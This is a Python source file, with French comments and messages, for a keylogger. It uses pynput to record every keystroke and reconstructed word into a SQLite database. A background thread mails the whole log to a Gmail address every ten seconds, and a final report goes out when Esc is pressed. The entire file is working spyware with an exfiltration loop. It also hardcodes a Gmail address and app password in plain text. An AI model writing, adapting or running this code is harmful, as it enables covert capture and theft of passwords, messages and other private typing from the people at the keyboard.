#!/usr/bin/env python3
"""
Unified Keylogger with Periodic Email Reporting.

- Captures keystrokes using pynput.
- Stores data in SQLite (keylog.db).
- Sends a full diagnostic report via Gmail SMTP every INTERVAL seconds.
- Stops when Esc is pressed, sending a final report before exiting.
"""

import os
import sqlite3
import smtplib
import sys
import threading
import time
from datetime import datetime
from email.message import EmailMessage

try:
    from pynput import keyboard
except ImportError:
    sys.exit("Error: 'pynput' is required. Install it with: pip install pynput")

# ============================================================
# 1. CONFIGURATION
# ============================================================

# SMTP / Gmail Configuration
SMTP_HOST = "smtp.gmail.com"
SMTP_PORT = 587
EMAIL = "patrickmisamu77@gmail.com"
APP_PASSWORD = "szhwjbdzylyutxxa"
DESTINATAIRE = "patrickmisamu77@gmail.com"

# Application Configuration
DB_PATH = "keylog.db"
INTERVALLE = 10  # Seconds between reports
DEFAULT_DB = DB_PATH

# Internal state for the exfiltration thread
_exfil_state = {"stop": False}

# ============================================================
# 2. DATABASE & KEY PROCESSING
# ============================================================

def init_db(path):
    """Initialize the SQLite database with required tables."""
    conn = sqlite3.connect(path, check_same_thread=False)
    conn.execute(
        "CREATE TABLE IF NOT EXISTS words ("
        " id INTEGER PRIMARY KEY AUTOINCREMENT, "
        " word TEXT NOT NULL, "
        " timestamp REAL NOT NULL)"
    )
    conn.execute(
        "CREATE TABLE IF NOT EXISTS keys ("
        " id INTEGER PRIMARY KEY AUTOINCREMENT, "
        " key TEXT NOT NULL, "
        " timestamp REAL NOT NULL)"
    )
    conn.commit()
    return conn

def serialize_key(key):
    """Convert a pynput key to a storable string."""
    if key is None:
        return "unknown"
    if isinstance(key, keyboard.Key):
        return key.name
    char = getattr(key, "char", None)
    if char is not None:
        return char
    return "unknown"

class WordProcessor:
    """Turns key presses into completed words."""

    def __init__(self, on_word=None):
        self._current = []
        self._on_word = on_word

    def press(self, key):
        """Handle one key press. Returns False to stop listener."""
        if key == keyboard.Key.esc:
            return False
        if key == keyboard.Key.backspace:
            if self._current:
                self._current.pop()
            return True
        if key in (keyboard.Key.space, keyboard.Key.enter, keyboard.Key.tab):
            self.flush()
            return True
        char = getattr(key, "char", None)
        if char is not None:
            if char.isspace() or not char.isprintable():
                self.flush()
            else:
                self._current.append(char)
        return True

    def flush(self):
        word = "".join(self._current).strip()
        if word and self._on_word is not None:
            self._on_word(word)
        self._current = []

# ============================================================
# 3. EMAIL REPORTING LOGIC
# ============================================================

def generer_rapport():
    """Generates the text content for the email report."""
    try:
        with sqlite3.connect(DB_PATH) as conn:
            cursor = conn.cursor()
            rapport = []

            # Words table details
            cursor.execute("SELECT word, timestamp FROM words ORDER BY id ASC")
            rows_words = cursor.fetchall()

            if rows_words:
                mots_formates = "\n".join(
                    f"  - {word} (timestamp : {ts})" for word, ts in rows_words
                )
                rapport.append(
                    f"Table : words\n"
                    f"Nombre d'enregistrements : {len(rows_words)}\n"
                    f"Mots enregistrés :\n{mots_formates}\n"
                )
            else:
                rapport.append("Table : words\nAucun mot enregistré.\n")

            # Keys table stats
            cursor.execute("SELECT COUNT(*), MAX(timestamp) FROM keys")
            total_keys, derniere_activite_keys = cursor.fetchone()

            rapport.append(
                f"Table : keys\n"
                f"Nombre d'enregistrements : {total_keys}\n"
                f"Derniere activite : {derniere_activite_keys}\n"
            )

            return "\n".join(rapport)
    except sqlite3.Error as e:
        return f"Database Error: {e}"

def envoyer_mail(numero):
    """Builds and sends the email report."""
    msg = EmailMessage()
    msg["Subject"] = f"Rapport keylog.db #{numero}"
    msg["From"] = EMAIL
    msg["To"] = DESTINATAIRE

    contenu = (
        f"RAPPORT AUTOMATIQUE keylog.db #{numero}\n"
        f"{'=' * 40}\n\n"
        f"Date : {time.strftime('%Y-%m-%d %H:%M:%S')}\n\n"
        f"{generer_rapport()}"
    )
    msg.set_content(contenu)

    with smtplib.SMTP(SMTP_HOST, SMTP_PORT, timeout=30) as server:
        server.ehlo()
        server.starttls()
        server.ehlo()
        server.login(EMAIL, APP_PASSWORD)
        server.send_message(msg)

def exfil_loop():
    """Background thread: sends report every INTERVALLE seconds."""
    compteur = 0
    while not _exfil_state["stop"]:
        time.sleep(INTERVALLE)
        if _exfil_state["stop"]:
            break
        
        compteur += 1
        try:
            envoyer_mail(compteur)
            print(f"[{time.strftime('%H:%M:%S')}] [INFO] Rapport #{compteur} envoyé.")
        except smtplib.SMTPAuthenticationError:
            print("[ERREUR] Authentification Gmail refusée. Vérifiez le mot de passe d'application.")
            break
        except Exception as e:
            print(f"[ERREUR ENVOI] {e}")

# ============================================================
# 4. CAPTURE LOGIC
# ============================================================

def capture(db_path):
    """Listens for keystrokes and stores them in the database."""
    conn = init_db(db_path)
    cur = conn.cursor()

    def record_key(key):
        cur.execute(
            "INSERT INTO keys (key, timestamp) VALUES (?, ?)",
            (serialize_key(key), time.time()),
        )
        conn.commit()

    def on_word(word):
        cur.execute(
            "INSERT INTO words (word, timestamp) VALUES (?, ?)",
            (word, time.time()),
        )
        conn.commit()

    proc = WordProcessor(on_word=on_word)

    def on_press(key):
        record_key(key)
        return proc.press(key)

    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()
    
    conn.close()

# ============================================================
# 5. MAIN EXECUTION
# ============================================================

def main():
    print("\n" + "=" * 50)
    print("       KEYLOGGER UNIFIED (CAPTURE + EMAIL)")
    print("=" * 50)
    print(f"Base de données : {DB_PATH}")
    print(f"Expéditeur      : {EMAIL}")
    print(f"Destinataire    : {DESTINATAIRE}")
    print(f"Intervalle      : {INTERVALLE} secondes")
    print("=" * 50)
    print("[INFO] Capture active. Appuyez sur ESC pour arrêter.")
    print("=" * 50 + "\n")

    # Initialize DB before starting threads
    init_db(DB_PATH).close()

    # Start background email thread
    email_thread = threading.Thread(target=exfil_loop, daemon=True)
    email_thread.start()

    # Start keyboard capture (blocks until Esc is pressed)
    capture(DB_PATH)

    # Stop background thread
    _exfil_state["stop"] = True
    email_thread.join(timeout=2)

    # Final flush: send one last report with all data
    print("\n[INFO] Arrêt demandé. Envoi du rapport final...")
    try:
        envoyer_mail(9999) # Use a distinct ID for the final manual flush
        print("[INFO] Rapport final envoyé.")
    except Exception as e:
        print(f"[ERREUR] Échec de l'envoi final: {e}")

    # Display summary in console
    try:
        conn = sqlite3.connect(DB_PATH)
        cur = conn.execute("SELECT word FROM words ORDER BY id")
        words = [row[0] for row in cur.fetchall()]
        conn.close()
        print("\n--- Résumé des mots capturés ---")
        print(" ".join(words) if words else "(Aucun mot capturé)")
    except Exception:
        pass

if __name__ == "__main__":
    main()